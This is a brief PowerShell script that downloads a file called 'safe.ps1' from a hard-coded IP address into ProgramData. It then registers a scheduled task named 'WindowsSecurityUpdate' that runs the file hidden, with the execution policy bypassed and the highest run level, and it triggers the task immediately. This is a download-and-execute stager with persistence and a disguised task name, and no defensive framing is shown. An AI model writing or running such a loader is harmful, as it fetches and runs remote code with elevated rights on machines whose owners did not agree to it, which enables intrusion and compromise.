# Define the script URL
$scriptUrl = "http://172.19.20.147:8080/safe.ps1"

# Define a persistent script path
$scriptPath = "$env:ProgramData\safe.ps1"

# Download the script
try {
    Invoke-WebRequest -Uri $scriptUrl -OutFile $scriptPath -UseBasicParsing
} catch {
    exit
}

# Define the task name
$taskName = "WindowsSecurityUpdate"

# Get the current time +1 minute for the start time
$time = (Get-Date).AddMinutes(1).ToString("HH:mm")

# Create a scheduled task to run as SYSTEM with highest privileges
try {
    schtasks /Create /TN "$taskName" /TR "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$scriptPath`"" /SC ONCE /ST $time /RL HIGHEST /F
} catch {
    exit
}

# Run the task immediately
try {
    schtasks /Run /TN "$taskName"
} catch {
    exit
}

